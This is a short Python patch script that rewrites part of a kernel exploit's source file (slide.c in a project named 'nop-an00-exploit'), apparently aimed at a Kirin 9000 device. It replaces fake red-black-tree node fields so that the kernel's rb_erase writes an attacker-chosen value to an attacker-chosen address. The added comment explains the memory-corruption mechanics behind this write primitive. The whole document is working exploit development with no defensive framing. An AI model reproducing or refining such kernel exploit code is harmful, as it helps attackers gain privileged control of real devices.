p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\slide.c'
s = open(p, encoding='utf-8').read()

old = """    {WAITER_TREE_ENTRY_OFF,
     ((SLIDE_RANDOM_BOOT_ID_DATA - 0x10) | 1ULL), "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, 0, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, SLIDE_LOGGERS_0_1, "tree_left"},"""
new = """    /* rb_erase path that actually fires here (measured): the erased node has
     * no left child, so
     *     __rb_change_child(node, child = rb_right, parent = pc & ~3, root)
     *     WRITE_ONCE(child->__rb_parent_color, pc)   ->   *(rb_right) = pc
     * i.e. the *value* is pc and the *address* is rb_right.  Put the logger
     * slot in pc and boot_id's .data field in rb_right. */
    {WAITER_TREE_ENTRY_OFF, SLIDE_LOGGERS_0_1, "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, SLIDE_RANDOM_BOOT_ID_DATA, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, 0, "tree_left"},"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('slide payload: value=pc, address=rb_right')
